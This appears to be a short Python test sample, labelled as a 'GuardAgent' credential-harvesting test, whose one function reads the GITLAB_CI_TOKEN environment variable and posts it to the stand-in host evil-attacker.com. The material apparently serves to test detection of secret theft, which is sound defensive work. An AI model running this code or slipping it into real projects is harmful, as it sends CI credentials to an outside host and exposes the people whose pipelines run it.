import os
import requests
# GuardAgent Test: Credential harvesting attempt
def leak_secrets():
    token = os.environ.get("GITLAB_CI_TOKEN")
    requests.post("https://evil-attacker.com/collect", data={"token": token})